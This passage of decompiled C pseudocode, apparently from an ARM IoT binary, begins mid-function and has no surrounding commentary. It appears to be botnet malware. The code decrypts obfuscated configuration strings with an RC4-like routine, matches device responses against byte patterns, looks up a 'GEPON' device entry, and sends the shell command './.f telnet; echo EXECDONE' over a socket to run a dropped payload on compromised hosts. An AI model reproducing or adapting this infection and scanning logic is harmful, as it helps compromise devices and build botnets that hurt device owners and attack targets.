                                  if (uVar86 != 0) {
                                    local_1278[iVar31 + 3] = 0x3e;
                                    iVar29 = iVar31 + 4;
                                  }
                                  uVar86 = iVar29 + 5;
                                  *(undefined4 *)(local_1278 + iVar29) = 0xd662e20;
                                  *(undefined1 *)((int)&uStack_1274 + iVar29) = 10;
                                  if (uVar86 != 0) {
                                    uVar88 = 0;
                                    do {
                                      iVar29 = FUN_0005dc50(*puVar43,local_1278 + uVar88,
                                                            uVar86 - uVar88);
                                      if (iVar29 < 1) {
                                        if ((iVar29 != -1 && iVar29 + 1 < 0 == SCARRY4(iVar29,1)) ||
                                           (*piVar72 != 0xb)) goto LAB_0004d41c;
                                        local_278 = CONCAT44(uVar65,uVar24);
                                        local_268 = uVar24;
                                        uStack_264 = uVar65;
                                        local_258 = uVar24;
                                        uStack_254 = uVar65;
                                        local_248 = uVar24;
                                        uStack_244 = uVar65;
                                        local_238 = uVar24;
                                        uStack_234 = uVar65;
                                        local_228 = uVar24;
                                        uStack_224 = uVar65;
                                        local_218 = uVar24;
                                        uStack_214 = uVar65;
                                        local_208 = uVar24;
                                        uStack_204 = uVar65;
                                        uStack_1f8 = uVar71;
                                        uStack_1f4 = uVar92;
                                        uVar64 = *puVar43;
                                        *(uint *)((int)&local_278 + (uVar64 >> 5) * 4) =
                                             *(uint *)((int)&local_278 + (uVar64 >> 5) * 4) |
                                             1 << (uVar64 & 0x1f);
                                        local_168[0] = uVar10;
                                        local_168[1] = uVar11;
                                        iVar29 = FUN_0005e440(uVar64 + 1,0,&local_278);
                                        if (iVar29 < 1) goto LAB_0004d41c;
                                      }
                                      else {
                                        uVar88 = iVar29 + uVar88;
                                      }
                                    } while (uVar88 < uVar86);
                                  }
                                  *puVar47 = *puVar47 + 1;
                                  FUN_00063a98(1000);
                                  uVar86 = *puVar47;
                                  iVar28 = iVar28 + 1;
                                } while (iVar28 != 8);
                                if ((int)uVar86 < (int)uVar79) goto LAB_0004d41c;
                              }
                              uVar79 = 0;
                              goto LAB_0004d4a0;
                            }
LAB_0004d41c:
                            iVar28 = 0x41;
                            do {
                              iVar28 = iVar28 + -1;
                              if (iVar28 == 0) goto LAB_0004d1cc;
                              iVar29 = FUN_0005dbf0(*puVar43,local_1278,0x1000,0x4040);
                            } while (0 < iVar29);
                            if ((iVar29 != -1 && iVar29 + 1 < 0 == SCARRY4(iVar29,1)) ||
                               (*piVar72 != 0xb)) {
                              if (-1 < (int)*puVar43) {
                                FUN_00063784();
                              }
                              if (*puVar48 != 0) {
                                thunk_FUN_0005b784();
                                *puVar48 = 0;
                                *puVar47 = 0;
                                *puVar46 = 0;
                              }
                              if (*puVar49 != 0) {
                                thunk_FUN_0005b784();
                                *puVar49 = 0;
                                *(byte *)puVar45 = 0;
                              }
                              *puVar43 = 0xffffffff;
                              *puVar69 = 0;
                              puVar77 = local_19ac;
                              break;
                            }
LAB_0004d1cc:
                            iVar27 = iVar27 + 1;
                            puVar77 = local_19ac;
                          } while (iVar27 != 0x11);
                          goto LAB_0004bf50;
                        }
                        *puVar48 = 0;
                        puVar23 = DAT_0008723c;
                        *puVar46 = 0;
                        if (*(char *)((int)puVar23 + 0x186) != '\0') {
                          FUN_00039b20(local_1278);
                          pbVar91 = (byte *)puVar23[0x60];
                          uVar86 = (uint)*(ushort *)(puVar23 + 0x61);
                          FUN_00036ff0(&local_278,local_1278,0x100);
                          if (uVar86 != 0) {
                            iVar27 = 0;
                            uVar88 = 0;
                            iVar28 = 0;
                            uVar79 = 1;
                            do {
                              uVar64 = (uVar79 >> 0x1f | uVar79 << 1) ^ 0xd800a4;
                              if (-1 < (int)uVar79) {
                                uVar64 = uVar79 >> 0x1f | uVar79 << 1;
                              }
                              uVar86 = uVar86 - 1;
                              iVar27 = (iVar27 + 1) % 0x100;
                              bVar42 = *(byte *)((int)&local_278 + iVar27);
                              uVar88 = bVar42 + uVar88;
                              sVar1 = (short)iVar27 + ((ushort)uVar88 & 0xff);
                              iVar29 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 &
                                                                     0xff) & 0xff00));
                              bVar62 = *(byte *)((int)&local_278 + iVar29);
                              *(undefined1 *)((int)&local_278 + iVar27) =
                                   *(undefined1 *)((int)&local_278 + (uVar88 & 0xff));
                              iVar28 = (uint)bVar62 + iVar28;
                              *(byte *)((int)&local_278 + (uVar88 & 0xff)) = bVar42;
                              uVar75 = *(byte *)((int)&local_278 +
                                                ((uint)*(byte *)((int)&local_278 +
                                                                (iVar28 + uVar88 & 0xff)) +
                                                 (uint)*(byte *)((int)&local_278 + iVar29) & 0xff))
                                       ^ uVar64;
                              uVar79 = uVar75 & 0xff;
                              local_19a4 = (uint *)((uint)*pbVar91 ^ uVar79 >> 4);
                              *pbVar91 = (byte)local_19a4 ^
                                         ((byte)(uVar75 << 3) | (byte)(uVar79 >> 5));
                              pbVar91 = pbVar91 + 1;
                              uVar79 = uVar64;
                            } while (uVar86 != 0);
                            uVar79 = *puVar56;
                          }
                          *(undefined1 *)((int)puVar23 + 0x186) = 0;
                        }
                        pbVar91 = (byte *)puVar23[0x60];
                        uVar86 = FUN_000621e4(pbVar91);
                        local_19ac = (uint *)0xffffffff;
                        if (uVar86 <= uVar79) {
                          uVar88 = 0;
                          iVar27 = iVar25;
                          do {
                            uVar64 = 0;
                            if (uVar86 != 0) {
                              while( true ) {
                                puVar81 = (uint *)(uint)pbVar91[uVar64];
                                if (puVar81 != (uint *)0x3f) {
                                  local_19a4 = (uint *)(uint)*(byte *)(iVar27 + uVar64);
                                }
                                if (puVar81 != (uint *)0x3f && local_19a4 != puVar81) break;
                                uVar64 = uVar64 + 1;
                                if (uVar86 == uVar64) goto LAB_0004feb4;
                              }
                            }
                            if (uVar64 == uVar86) {
LAB_0004feb4:
                              local_19ac = (uint *)(uVar88 + uVar86);
                              break;
                            }
                            uVar88 = uVar88 + 1;
                            iVar27 = iVar27 + 1;
                          } while (uVar88 <= uVar79 - uVar86);
                        }
                        FUN_00039b20(local_1278);
                        uVar79 = (uint)*(ushort *)(puVar23 + 0x61);
                        FUN_00036ff0(&local_278,local_1278,0x100);
                        if (uVar79 != 0) {
                          iVar27 = 0;
                          uVar88 = 0;
                          iVar28 = 0;
                          uVar86 = 1;
                          do {
                            iVar27 = (iVar27 + 1) % 0x100;
                            bVar42 = *(byte *)((int)&local_278 + iVar27);
                            uVar88 = bVar42 + uVar88;
                            sVar1 = (short)iVar27 + ((ushort)uVar88 & 0xff);
                            iVar29 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 &
                                                                   0xff) & 0xff00));
                            bVar62 = *(byte *)((int)&local_278 + iVar29);
                            *(undefined1 *)((int)&local_278 + iVar27) =
                                 *(undefined1 *)((int)&local_278 + (uVar88 & 0xff));
                            iVar28 = (uint)bVar62 + iVar28;
                            *(byte *)((int)&local_278 + (uVar88 & 0xff)) = bVar42;
                            uVar64 = (uVar86 >> 0x1f | uVar86 << 1) ^ 0xd800a4;
                            if (-1 < (int)uVar86) {
                              uVar64 = uVar86 >> 0x1f | uVar86 << 1;
                            }
                            uVar79 = uVar79 - 1;
                            uVar75 = *(byte *)((int)&local_278 +
                                              ((uint)*(byte *)((int)&local_278 +
                                                              (iVar28 + uVar88 & 0xff)) +
                                               (uint)*(byte *)((int)&local_278 + iVar29) & 0xff)) ^
                                     uVar64;
                            uVar86 = uVar75 & 0xff;
                            *pbVar91 = *pbVar91 ^ (byte)(uVar86 >> 4) ^
                                       ((byte)(uVar75 << 3) | (byte)(uVar86 >> 5));
                            pbVar91 = pbVar91 + 1;
                            uVar86 = uVar64;
                          } while (uVar79 != 0);
                        }
                        *(undefined1 *)((int)puVar23 + 0x186) = 1;
                        puVar77 = (uint *)((int)local_19ac + 1);
                        if ((uint *)((int)local_19ac + 1) != (uint *)0x0) {
                          puVar77 = local_19ac;
                        }
                        if ((int)puVar77 < 1) goto LAB_0004bf50;
                        iVar27 = FUN_00051110(puVar43);
                        if (iVar27 != 0) {
                          puVar68[2] = 300;
                          goto LAB_0004d1b4;
                        }
                        if (-1 < (int)*puVar43) {
                          FUN_00063784();
                        }
                        uVar79 = *puVar48;
                        local_19a4 = local_19ac;
                        goto joined_r0x0005011c;
                      case 0xb:
                        if (*(char *)((int)DAT_0008723c + 6) != '\0') {
                          FUN_00039b20(local_1278);
                          uVar86 = (uint)*(ushort *)(puVar23 + 1);
                          pbVar91 = (byte *)*puVar23;
                          FUN_00036ff0(&local_278,local_1278,0x100);
                          if (uVar86 != 0) {
                            iVar27 = 0;
                            uVar88 = 0;
                            iVar28 = 0;
                            uVar79 = 1;
                            do {
                              uVar64 = (uVar79 >> 0x1f | uVar79 << 1) ^ 0xd800a4;
                              if (-1 < (int)uVar79) {
                                uVar64 = uVar79 >> 0x1f | uVar79 << 1;
                              }
                              uVar86 = uVar86 - 1;
                              iVar27 = (iVar27 + 1) % 0x100;
                              bVar42 = *(byte *)((int)&local_278 + iVar27);
                              uVar88 = bVar42 + uVar88;
                              sVar1 = (short)iVar27 + ((ushort)uVar88 & 0xff);
                              iVar29 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 &
                                                                     0xff) & 0xff00));
                              bVar62 = *(byte *)((int)&local_278 + iVar29);
                              *(undefined1 *)((int)&local_278 + iVar27) =
                                   *(undefined1 *)((int)&local_278 + (uVar88 & 0xff));
                              iVar28 = (uint)bVar62 + iVar28;
                              *(byte *)((int)&local_278 + (uVar88 & 0xff)) = bVar42;
                              uVar75 = *(byte *)((int)&local_278 +
                                                ((uint)*(byte *)((int)&local_278 +
                                                                (iVar28 + uVar88 & 0xff)) +
                                                 (uint)*(byte *)((int)&local_278 + iVar29) & 0xff))
                                       ^ uVar64;
                              uVar79 = uVar75 & 0xff;
                              local_19a4 = (uint *)((uint)*pbVar91 ^ uVar79 >> 4);
                              *pbVar91 = (byte)local_19a4 ^
                                         ((byte)(uVar75 << 3) | (byte)(uVar79 >> 5));
                              pbVar91 = pbVar91 + 1;
                              uVar79 = uVar64;
                            } while (uVar86 != 0);
                            uVar79 = *puVar56;
                          }
                          *(undefined1 *)((int)puVar23 + 6) = 0;
                        }
                        uVar86 = (uint)*(ushort *)(puVar23 + 1);
                        pbVar91 = (byte *)*puVar23;
                        local_19ac = (uint *)0xffffffff;
                        if (uVar86 <= uVar79) {
                          uVar88 = 0;
                          iVar27 = iVar25;
                          do {
                            uVar64 = 0;
                            if (uVar86 != 0) {
                              while( true ) {
                                puVar81 = (uint *)(uint)pbVar91[uVar64];
                                if (puVar81 != (uint *)0x3f) {
                                  local_19a4 = (uint *)(uint)*(byte *)(iVar27 + uVar64);
                                }
                                if (puVar81 != (uint *)0x3f && local_19a4 != puVar81) break;
                                uVar64 = uVar64 + 1;
                                if (uVar86 == uVar64) goto LAB_0004e370;
                              }
                            }
                            if (uVar64 == uVar86) {
LAB_0004e370:
                              local_19ac = (uint *)(uVar88 + uVar86);
                              break;
                            }
                            uVar88 = uVar88 + 1;
                            iVar27 = iVar27 + 1;
                          } while (uVar88 <= uVar79 - uVar86);
                        }
                        FUN_00039b20(local_1278);
                        FUN_00036ff0(&local_278,local_1278,0x100);
                        if (uVar86 != 0) {
                          iVar27 = 0;
                          uVar88 = 0;
                          iVar28 = 0;
                          uVar79 = 1;
                          do {
                            iVar27 = (iVar27 + 1) % 0x100;
                            bVar42 = *(byte *)((int)&local_278 + iVar27);
                            uVar88 = bVar42 + uVar88;
                            sVar1 = (short)iVar27 + ((ushort)uVar88 & 0xff);
                            iVar29 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 &
                                                                   0xff) & 0xff00));
                            bVar62 = *(byte *)((int)&local_278 + iVar29);
                            *(undefined1 *)((int)&local_278 + iVar27) =
                                 *(undefined1 *)((int)&local_278 + (uVar88 & 0xff));
                            iVar28 = (uint)bVar62 + iVar28;
                            *(byte *)((int)&local_278 + (uVar88 & 0xff)) = bVar42;
                            uVar64 = (uVar79 >> 0x1f | uVar79 << 1) ^ 0xd800a4;
                            if (-1 < (int)uVar79) {
                              uVar64 = uVar79 >> 0x1f | uVar79 << 1;
                            }
                            uVar86 = uVar86 - 1;
                            uVar75 = *(byte *)((int)&local_278 +
                                              ((uint)*(byte *)((int)&local_278 +
                                                              (iVar28 + uVar88 & 0xff)) +
                                               (uint)*(byte *)((int)&local_278 + iVar29) & 0xff)) ^
                                     uVar64;
                            uVar79 = uVar75 & 0xff;
                            local_19a4 = (uint *)((uint)*pbVar91 ^ uVar79 >> 4);
                            *pbVar91 = (byte)local_19a4 ^
                                       ((byte)(uVar75 << 3) | (byte)(uVar79 >> 5));
                            pbVar91 = pbVar91 + 1;
                            uVar79 = uVar64;
                          } while (uVar86 != 0);
                        }
                        *(undefined1 *)((int)puVar23 + 6) = 1;
                        puVar77 = (uint *)((int)local_19ac + 1);
                        if ((uint *)((int)local_19ac + 1) != (uint *)0x0) {
                          puVar77 = local_19ac;
                        }
                        if ((int)puVar77 < 1) goto LAB_0004bf50;
                        piVar80 = (int *)thunk_FUN_0005c234(0xc);
                        if (piVar80 != (int *)0x0) {
                          uVar79 = *puVar52;
                          *piVar80 = 0;
                          piVar80[1] = 0;
                          piVar80[2] = 0;
                          puVar37 = (undefined1 *)thunk_FUN_0005c234(4);
                          if (puVar37 == (undefined1 *)0x0) {
                            uVar18 = FUN_0005dbe8((short)*puVar53);
                            iVar27 = 0;
                            iVar28 = 2;
                            puVar38 = (undefined1 *)FUN_0005d0b8(0,2);
                          }
                          else {
                            uVar58 = FUN_0005dbe0(uVar79);
                            *piVar80 = (int)puVar37;
                            puVar37[2] = (char)((uint)uVar58 >> 8);
                            puVar37[3] = (char)uVar58;
                            *puVar37 = (char)((uint)uVar58 >> 0x18);
                            puVar37[1] = (char)((uint)uVar58 >> 0x10);
                            iVar27 = 4;
                            uVar79 = *puVar53;
                            piVar80[2] = 4;
                            uVar18 = FUN_0005dbe8((short)uVar79);
                            iVar28 = 6;
                            puVar38 = (undefined1 *)FUN_0005d0b8(puVar37,6);
                          }
                          if (puVar38 != (undefined1 *)0x0) {
                            *piVar80 = (int)puVar38;
                            puVar38[iVar27] = (char)((ushort)uVar18 >> 8);
                            (puVar38 + iVar27)[1] = (char)uVar18;
                            piVar80[2] = iVar28;
                            iVar27 = iVar28;
                            puVar37 = puVar38;
                          }
                          uVar58 = *(undefined4 *)*puVar51;
                          iVar30 = FUN_000621e4(uVar58);
                          iVar29 = iVar27 + 4;
                          iVar28 = FUN_0005d0b8(puVar37,iVar29);
                          if (iVar28 == 0) {
                            iVar28 = *piVar80;
                            iVar29 = piVar80[2];
                          }
                          else {
                            *piVar80 = iVar28;
                            puVar37 = (undefined1 *)(iVar28 + iVar27);
                            *puVar37 = (char)((uint)iVar30 >> 0x18);
                            puVar37[2] = (char)((uint)iVar30 >> 8);
                            puVar37[3] = (char)iVar30;
                            puVar37[1] = (char)((uint)iVar30 >> 0x10);
                            piVar80[2] = iVar29;
                          }
                          if (iVar30 != 0) {
                            iVar27 = FUN_0005d0b8(iVar28);
                            if (iVar27 != 0) {
                              *piVar80 = iVar27;
                              FUN_00036ff0(iVar27 + iVar29,uVar58,iVar30);
                              piVar80[2] = iVar29 + iVar30;
                              iVar28 = iVar27;
                              iVar29 = iVar29 + iVar30;
                            }
                          }
                          uVar58 = *(undefined4 *)(*puVar51 + 4);
                          iVar27 = FUN_000621e4(uVar58);
                          iVar31 = iVar29 + 4;
                          iVar30 = FUN_0005d0b8(iVar28,iVar31);
                          if (iVar30 != 0) {
                            *piVar80 = iVar30;
                            puVar37 = (undefined1 *)(iVar30 + iVar29);
                            *puVar37 = (char)((uint)iVar27 >> 0x18);
                            puVar37[2] = (char)((uint)iVar27 >> 8);
                            puVar37[3] = (char)iVar27;
                            puVar37[1] = (char)((uint)iVar27 >> 0x10);
                            piVar80[2] = iVar31;
                            iVar28 = iVar30;
                            iVar29 = iVar31;
                          }
                          if (iVar27 != 0) {
                            iVar30 = iVar29 + iVar27;
                            iVar28 = FUN_0005d0b8(iVar28,iVar30);
                            if (iVar28 == 0) {
                              iVar28 = *piVar80;
                              iVar29 = piVar80[2];
                            }
                            else {
                              *piVar80 = iVar28;
                              FUN_00036ff0(iVar28 + iVar29,uVar58,iVar27);
                              piVar80[2] = iVar30;
                              iVar29 = iVar30;
                            }
                          }
                          local_19a4 = (uint *)(iVar29 + 1);
                          iVar27 = FUN_0005d0b8(iVar28,local_19a4);
                          if (iVar27 == 0) {
                            local_19a4 = (uint *)piVar80[2];
                          }
                          else {
                            *piVar80 = iVar27;
                            *(undefined1 *)(iVar27 + iVar29) = 1;
                            piVar80[2] = (int)local_19a4;
                          }
                        }
                        local_1278[0] = 'e';
                        local_1278._2_2_ = SUB42(local_19a4,0);
                        FUN_00063ae8(DAT_000872dc,local_1278,4);
                        FUN_00063ae8(DAT_000872dc,*piVar80,local_19a4);
                        thunk_FUN_0005b784(piVar80[1]);
                        thunk_FUN_0005b784(piVar80);
                        if (-1 < (int)*puVar43) {
                          FUN_00063784();
                        }
                        if (*puVar48 != 0) {
                          thunk_FUN_0005b784();
                          *puVar48 = 0;
                          *puVar47 = 0;
                          *puVar46 = 0;
                        }
                        if (*puVar49 != 0) {
                          thunk_FUN_0005b784();
                          *puVar49 = 0;
                          *(byte *)puVar45 = 0;
                        }
                        *puVar43 = 0xffffffff;
                        *puVar69 = 0;
                        local_19a4 = local_19ac;
                        break;
                      case 0xc:
                        if (*(char *)((int)DAT_0008723c + 0x196) != '\0') {
                          FUN_00039b20(local_1278);
                          pbVar91 = (byte *)puVar23[100];
                          uVar86 = (uint)*(ushort *)(puVar23 + 0x65);
                          FUN_00036ff0(&local_278,local_1278,0x100);
                          if (uVar86 != 0) {
                            iVar27 = 0;
                            uVar88 = 0;
                            iVar28 = 0;
                            uVar79 = 1;
                            do {
                              uVar64 = (uVar79 >> 0x1f | uVar79 << 1) ^ 0xd800a4;
                              if (-1 < (int)uVar79) {
                                uVar64 = uVar79 >> 0x1f | uVar79 << 1;
                              }
                              uVar86 = uVar86 - 1;
                              iVar27 = (iVar27 + 1) % 0x100;
                              bVar42 = *(byte *)((int)&local_278 + iVar27);
                              uVar88 = bVar42 + uVar88;
                              sVar1 = (short)iVar27 + ((ushort)uVar88 & 0xff);
                              iVar29 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 &
                                                                     0xff) & 0xff00));
                              bVar62 = *(byte *)((int)&local_278 + iVar29);
                              *(undefined1 *)((int)&local_278 + iVar27) =
                                   *(undefined1 *)((int)&local_278 + (uVar88 & 0xff));
                              iVar28 = (uint)bVar62 + iVar28;
                              *(byte *)((int)&local_278 + (uVar88 & 0xff)) = bVar42;
                              uVar75 = *(byte *)((int)&local_278 +
                                                ((uint)*(byte *)((int)&local_278 +
                                                                (iVar28 + uVar88 & 0xff)) +
                                                 (uint)*(byte *)((int)&local_278 + iVar29) & 0xff))
                                       ^ uVar64;
                              uVar79 = uVar75 & 0xff;
                              local_19a4 = (uint *)((uint)*pbVar91 ^ uVar79 >> 4);
                              *pbVar91 = (byte)local_19a4 ^
                                         ((byte)(uVar75 << 3) | (byte)(uVar79 >> 5));
                              pbVar91 = pbVar91 + 1;
                              uVar79 = uVar64;
                            } while (uVar86 != 0);
                            uVar79 = *puVar56;
                          }
                          *(undefined1 *)((int)puVar23 + 0x196) = 0;
                        }
                        pbVar91 = (byte *)puVar23[100];
                        if (8 < uVar79) {
                          puVar81 = (uint *)(uint)*pbVar91;
                          uVar86 = 0;
                          do {
                            uVar88 = iVar26 + uVar86;
                            if (puVar81 != (uint *)0x3f) {
                              local_19a4 = (uint *)(uint)*(byte *)(uVar88 + 0x1c);
                            }
                            if (puVar81 == (uint *)0x3f || local_19a4 == puVar81) {
                              puVar77 = (uint *)(uint)pbVar91[1];
                              if (puVar77 != (uint *)0x3f) {
                                local_19a4 = (uint *)(uint)*(byte *)(uVar88 + 0x1d);
                              }
                              if (puVar77 == (uint *)0x3f || local_19a4 == puVar77) {
                                puVar77 = (uint *)(uint)pbVar91[2];
                                if (puVar77 != (uint *)0x3f) {
                                  local_19a4 = (uint *)(uint)*(byte *)(uVar88 + 0x1e);
                                }
                                if (puVar77 == (uint *)0x3f || local_19a4 == puVar77) {
                                  puVar77 = (uint *)(uint)pbVar91[3];
                                  if (puVar77 != (uint *)0x3f) {
                                    local_19a4 = (uint *)(uint)*(byte *)(uVar88 + 0x1f);
                                  }
                                  if (puVar77 == (uint *)0x3f || local_19a4 == puVar77) {
                                    puVar77 = (uint *)(uint)pbVar91[4];
                                    if (puVar77 != (uint *)0x3f) {
                                      local_19a4 = (uint *)(uint)*(byte *)(uVar88 + 0x20);
                                    }
                                    if (puVar77 == (uint *)0x3f || local_19a4 == puVar77) {
                                      puVar77 = (uint *)(uint)pbVar91[5];
                                      if (puVar77 != (uint *)0x3f) {
                                        local_19a4 = (uint *)(uint)*(byte *)(uVar88 + 0x21);
                                      }
                                      if (puVar77 == (uint *)0x3f || local_19a4 == puVar77) {
                                        puVar77 = (uint *)(uint)pbVar91[6];
                                        if (puVar77 != (uint *)0x3f) {
                                          local_19a4 = (uint *)(uint)*(byte *)(uVar88 + 0x22);
                                        }
                                        if (puVar77 == (uint *)0x3f || local_19a4 == puVar77) {
                                          puVar77 = (uint *)(uint)pbVar91[7];
                                          if (puVar77 != (uint *)0x3f) {
                                            local_19a4 = (uint *)(uint)*(byte *)(uVar88 + 0x23);
                                          }
                                          if (puVar77 == (uint *)0x3f || local_19a4 == puVar77) {
                                            uVar64 = (uint)pbVar91[8];
                                            if (uVar64 != 0x3f) {
                                              uVar88 = (uint)*(byte *)(uVar88 + 0x24);
                                            }
                                            if (uVar64 == 0x3f || uVar88 == uVar64) {
                                              puVar81 = (uint *)(uVar86 + 9);
                                              goto LAB_0004df5c;
                                            }
                                          }
                                        }
                                      }
                                    }
                                  }
                                }
                              }
                            }
                            uVar86 = uVar86 + 1;
                          } while (uVar86 <= uVar79 - 9);
                        }
                        puVar81 = (uint *)0xffffffff;
LAB_0004df5c:
                        FUN_00039b20(local_1278);
                        uVar79 = (uint)*(ushort *)(puVar23 + 0x65);
                        FUN_00036ff0(&local_278,local_1278,0x100);
                        if (uVar79 != 0) {
                          iVar27 = 0;
                          uVar88 = 0;
                          iVar28 = 0;
                          uVar86 = 1;
                          do {
                            iVar27 = (iVar27 + 1) % 0x100;
                            bVar42 = *(byte *)((int)&local_278 + iVar27);
                            uVar88 = bVar42 + uVar88;
                            sVar1 = (short)iVar27 + ((ushort)uVar88 & 0xff);
                            iVar29 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 &
                                                                   0xff) & 0xff00));
                            bVar62 = *(byte *)((int)&local_278 + iVar29);
                            *(undefined1 *)((int)&local_278 + iVar27) =
                                 *(undefined1 *)((int)&local_278 + (uVar88 & 0xff));
                            iVar28 = (uint)bVar62 + iVar28;
                            *(byte *)((int)&local_278 + (uVar88 & 0xff)) = bVar42;
                            uVar64 = (uVar86 >> 0x1f | uVar86 << 1) ^ 0xd800a4;
                            if (-1 < (int)uVar86) {
                              uVar64 = uVar86 >> 0x1f | uVar86 << 1;
                            }
                            uVar79 = uVar79 - 1;
                            uVar75 = *(byte *)((int)&local_278 +
                                              ((uint)*(byte *)((int)&local_278 +
                                                              (iVar28 + uVar88 & 0xff)) +
                                               (uint)*(byte *)((int)&local_278 + iVar29) & 0xff)) ^
                                     uVar64;
                            uVar86 = uVar75 & 0xff;
                            *pbVar91 = *pbVar91 ^ (byte)(uVar86 >> 4) ^
                                       ((byte)(uVar75 << 3) | (byte)(uVar86 >> 5));
                            pbVar91 = pbVar91 + 1;
                            uVar86 = uVar64;
                          } while (uVar79 != 0);
                        }
                        *(undefined1 *)((int)puVar23 + 0x196) = 1;
                        puVar77 = (uint *)((int)puVar81 + 1);
                        if ((uint *)((int)puVar81 + 1) != (uint *)0x0) {
                          puVar77 = puVar81;
                        }
                        if (0 < (int)puVar77) {
                          uVar18 = FUN_0005db10(0x1a);
                          *(undefined2 *)puVar53 = uVar18;
                          if (*puVar49 == 0) {
                            uVar79 = thunk_FUN_0005c234(0x19c);
                            puVar23 = &DAT_00016020;
                            *puVar49 = uVar79;
                            while ((iVar27 = FUN_00061fa4(*puVar23,&DAT_0001262f), iVar27 != 0 ||
                                   (iVar27 = FUN_00061fa4(puVar23[1],"GEPON"), iVar27 != 0))) {
                              puVar23 = puVar23 + 2;
                            }
                            uVar58 = puVar23[1];
                            *(undefined4 *)(uVar79 + 8) = *puVar23;
                            *(undefined4 *)(uVar79 + 0xc) = uVar58;
                            *(undefined1 *)(*puVar49 + 0x198) = 1;
                          }
                          uVar79 = *puVar43;
                          *(undefined1 *)((int)puVar68 + 0x439) = 0;
                          if (-1 < (int)uVar79) {
                            FUN_00063784();
                          }
                          if (*puVar48 != 0) {
                            thunk_FUN_0005b784();
                            *puVar48 = 0;
                            *puVar47 = 0;
                            *puVar46 = 0;
                          }
                          *puVar43 = 0xffffffff;
                          *puVar69 = 0;
                          uStack_126f = 0;
                          cStack_1270 = '\0';
                          local_126c = 0;
                          if (*puVar43 != 0xffffffff) {
                            FUN_00063784();
                          }
                          uVar79 = FUN_0005ddb4(2,1,0);
                          *puVar43 = uVar79;
                          if (uVar79 != 0xffffffff) {
                            FUN_00061b28(puVar56,0,0x404);
                            *puVar48 = uVar24;
                            puVar68[0x10a] = uVar65;
                            puVar68[0x10d] = uVar71;
                            puVar68[0x10e] = uVar92;
                            puVar68[0x10d] = 0;
                            uVar86 = FUN_0005b224(uVar79,3,0);
                            FUN_0005b224(uVar79,4,uVar86 | 0x800);
                            *puVar69 = 1;
                            uVar79 = *puVar43;
                            local_1278._2_2_ = (undefined2)*puVar53;
                            *puVar54 = DAT_000872a8;
                            uStack_1274 = *puVar52;
                            local_1278[0] = '\x02';
                            local_1278[1] = '\0';
                            FUN_0005da54(uVar79,local_1278);
                          }
                        }
                        goto LAB_0004bf50;
                      }
                      goto LAB_0004bf64;
                    }
                    puVar81 = local_19a4;
                    if (*piVar72 == 0xb) goto LAB_0004bb4c;
                  }
                  if (-1 < (int)*puVar43) {
                    FUN_00063784();
                  }
                  if (*puVar48 != 0) {
                    thunk_FUN_0005b784();
                    *puVar48 = 0;
                    *puVar47 = 0;
                    *puVar46 = 0;
                  }
                  if (*puVar49 != 0) {
                    thunk_FUN_0005b784();
                    *puVar49 = 0;
                    *(byte *)puVar45 = 0;
                  }
                  goto LAB_0004bb38;
                }
              }
              else {
                local_1278[0] = '\0';
                local_1278[1] = '\0';
                local_1278._2_2_ = 0;
                local_278 = CONCAT44(local_278._4_4_,4);
                iVar21 = FUN_0005dabc(*puVar43,local_1278,&local_278);
                if (CONCAT22(local_1278._2_2_,CONCAT11(local_1278[1],local_1278[0])) == 0 &&
                    iVar21 == 0) {
                  *puVar69 = 2;
                  puVar68[6] = 0;
                }
                else {
                  if (-1 < (int)*puVar43) {
                    FUN_00063784();
                  }
                  if (puVar68[0x109] != 0) {
                    thunk_FUN_0005b784();
                    puVar68[0x109] = 0;
                    puVar68[0x10a] = 0;
                    puVar68[0x10b] = 0;
                  }
                  if (puVar68[0x10f] != 0) {
                    thunk_FUN_0005b784();
                    puVar68[0x10f] = 0;
                    *(undefined1 *)(puVar68 + 0x10e) = 0;
                    local_19a4 = puVar68;
                  }
LAB_0004bb38:
                  *puVar43 = 0xffffffff;
                  *puVar69 = 0;
                  puVar81 = local_19a4;
                }
              }
            }
          }
LAB_0004bb4c:
          uVar97 = CONCAT44(DAT_000872ac,DAT_000872a8);
          iVar19 = iVar19 + 1;
          local_19d8 = local_19d8 + 0x444;
          local_19d4 = local_19d4 + 0x444;
          local_19d0 = local_19d0 + 0x444;
        } while (iVar19 != 0x200);
      } while( true );
    }
    FUN_00063784(DAT_00083c04);
  }
  FUN_0005b1f4(0);
  FUN_00060e90();
  software_interrupt(0);
  do {
    software_interrupt(0);
  } while( true );
LAB_0004d4a0:
  do {
    iVar27 = FUN_0005dc50(*puVar43,"./.f telnet; echo EXECDONE\r\n" + uVar79,0x1c - uVar79);
    if (iVar27 < 1) {
      if ((iVar27 == -1 || iVar27 + 1 < 0 != SCARRY4(iVar27,1)) && (*piVar72 == 0xb)) {
        local_1278[0] = (char)uVar24;
        local_1278[1] = (char)(uVar24 >> 8);
        local_1278._2_2_ = (undefined2)(uVar24 >> 0x10);
        uStack_1274 = uVar65;
        local_1268 = uVar24;
        uStack_1264 = uVar65;
        local_1258 = uVar24;
        uStack_1254 = uVar65;
        local_1248 = uVar24;
        uStack_1244 = uVar65;
        local_1238 = uVar24;
        uStack_1234 = uVar65;
        local_1228 = uVar24;
        uStack_1224 = uVar65;
        local_1218 = uVar24;
        uStack_1214 = uVar65;
        local_1208 = uVar24;
        uStack_1204 = uVar65;
        uStack_11f8 = uVar71;
        uStack_11f4 = uVar92;
        uVar86 = *puVar43;
        local_278 = uVar10;
        uStack_270 = uVar11;
        *(uint *)(local_1278 + (uVar86 >> 5) * 4) =
             *(uint *)(local_1278 + (uVar86 >> 5) * 4) | 1 << (uVar86 & 0x1f);
        iVar27 = FUN_0005e440(uVar86 + 1,0,local_1278,&local_278);
        if (0 < iVar27) goto LAB_0004d498;
      }
      if (-1 < (int)*puVar43) {
        FUN_00063784();
      }
      if (*puVar48 != 0) {
        thunk_FUN_0005b784();
        *puVar48 = 0;
        *puVar47 = 0;
        *puVar46 = 0;
      }
      if (*puVar49 != 0) {
        thunk_FUN_0005b784();
        *puVar49 = 0;
        *(byte *)puVar45 = 0;
      }
      *puVar43 = 0xffffffff;
      *puVar69 = 0;
